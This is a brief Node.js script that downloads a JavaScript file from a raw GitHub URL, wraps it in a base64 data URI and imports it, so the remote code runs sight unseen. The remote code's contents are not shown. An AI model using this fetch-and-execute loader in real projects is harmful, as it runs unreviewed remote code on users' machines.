

const url = 'https://raw.githubusercontent.com/nirgranthi/til/refs/heads/main/misc/haveagoodday.js';

(async () => {
  try {
    const response = await fetch(url);
    if (!response.ok) throw new Error(`Failed to fetch: ${response.statusText}`);
    const scriptText = await response.text();

    const dataUri = `data:text/javascript;base64,${Buffer.from(scriptText).toString('base64')}`;

    await import(dataUri);
    } catch (err) {
    console.error("Error executing script:", err);
  }
})();